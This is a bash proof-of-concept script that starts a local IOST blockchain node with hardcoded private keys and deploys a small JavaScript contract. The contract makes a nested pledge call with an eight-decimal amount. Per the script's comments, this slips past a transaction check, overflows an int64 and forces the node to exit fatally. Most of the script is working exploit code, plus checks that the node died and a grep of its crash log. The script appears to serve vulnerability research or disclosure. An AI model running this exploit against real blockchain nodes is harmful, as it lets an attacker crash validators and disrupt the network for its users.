#!/usr/bin/env bash
# zzgas2: nested blockchain.call to gas.iost/pledge bypasses CheckBadTx >2 decimal rule.
# amount 500000.12345678 -> pledgeAmountF (scale 8) * GasLimit 300000 overflows int64 -> limitDelta=nil
# gasDelta ok -> t==0 branch -> SetGasPledgeTotal(name,totalDelta) -> putFixed(value.Err!=nil) -> ilog.Fatalf -> exit(1)
set -u
export LD_LIBRARY_PATH="$PWD/vm/v8vm/v8/libv8/_linux_amd64"
ADMIN_KEY="K1AqHEnk8Y4PEeY2UzyQJEUUgFhDK21tUGsoG49Mrqgx8n69iMWR91UdDYeAr6tWotNEtdSeNiiqguJwZNVP4sB"
IW=(./bin/iwallet -s 127.0.0.1:30002 --chain_id 1020 --account_dir /tmp/iwg2 --expiration 90)
rm -rf /tmp/iwg2; mkdir -p /tmp/iwg2
sep() { echo; echo "===== $* ====="; }
alive() { kill -0 "$(cat /tmp/nodeGAS2.pid)" 2>/dev/null && echo alive || echo dead; }

cat > /tmp/gas2.yml <<YML
acc:
  id: producer000
  seckey: "1rANSfcRzr4HkhbUFZ7L1Zp69JZZHiDDq5v7dNSbbEqeU4jxy3fszV4HGiaLQEyqVpS1dKT9g7zCVRxBVzuiUzB"
  algorithm: ed25519
genesis: config/genesis
vm:
  jspath: vm/v8vm/v8/libjs/
  loglevel: ""
db:
  ldbpath: storageG2
p2p:
  listenaddr: 127.0.0.1:30000
  seednodes: []
  chainid: 1020
  version: 1
  datapath: p2pG2
  inboundConn: 20
  outboundConn: 10
  adminPort: 30005
rpc:
  enable: true
  gatewayaddr: 127.0.0.1:30001
  grpcaddr: 127.0.0.1:30002
  trytx: false
  exectx: false
  allowOrigins:
    - "*"
debug:
  listenaddr: 127.0.0.1:30003
log:
  filelog:
    path: logsG2
    level: info
    enable: true
  consolelog:
    level: info
    enable: true
YML
rm -rf storageG2 p2pG2 logsG2; mkdir -p storageG2 p2pG2 logsG2
./bin/iserver -f /tmp/gas2.yml > nodeGAS2.log 2>&1 &
echo $! > /tmp/nodeGAS2.pid
for _ in $(seq 1 60); do curl -s -m 2 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | grep -q head_block && break; sleep 2; done
sleep 6
sep "import admin + fund gas/ram"
"${IW[@]}" account import admin "$ADMIN_KEY" 2>&1 | tail -1
"${IW[@]}" sys gas-pledge 100 --account admin 2>&1 | tail -1
"${IW[@]}" sys ram-buy 200000 --account admin 2>&1 | tail -1
sleep 2

cat > /tmp/boom.js <<'JS'
class Contract {
    init() {
    }
    boom() {
        blockchain.call("gas.iost", "pledge", JSON.stringify(["admin", "foundation", "500000.12345678"]));
        return "";
    }
}
module.exports = Contract;
JS
cat > /tmp/boom.abi <<'ABI'
{"lang":"javascript","version":"1.0.0","abi":[{"name":"boom","args":[]}]}
ABI
sep "publish boom contract"
POUT=$(timeout 120 "${IW[@]}" publish /tmp/boom.js /tmp/boom.abi --account admin 2>&1)
echo "$POUT" | tail -4
CID=$(echo "$POUT" | grep -o 'Contract[1-9A-HJ-NP-Za-km-z]*' | tail -1)
echo "CID=$CID"
sleep 2
sep "control: plain pledge with 8 decimals at tx level (should be rejected by CheckBadTx)"
timeout 60 "${IW[@]}" sys gas-pledge 500000.12345678 --account admin 2>&1 | tail -3
sleep 2
sep "attack: call $CID boom"
timeout 60 "${IW[@]}" call "$CID" boom '[]' --account admin 2>&1 | tail -6
sleep 5
sep "node status"
alive
echo "--- fatal/panic lines"
grep -a -n "panic:\|Fatal\|GasHandler putFixed\|should not reach\|invalid memory" nodeGAS2.log | head -10
echo "--- tail 30"
tail -30 nodeGAS2.log
echo "--- nodeGAS2.log size: $(wc -c < nodeGAS2.log)"
kill $(cat /tmp/nodeGAS2.pid) 2>/dev/null || true
sleep 2
echo "===== ZZGAS2 DONE ====="
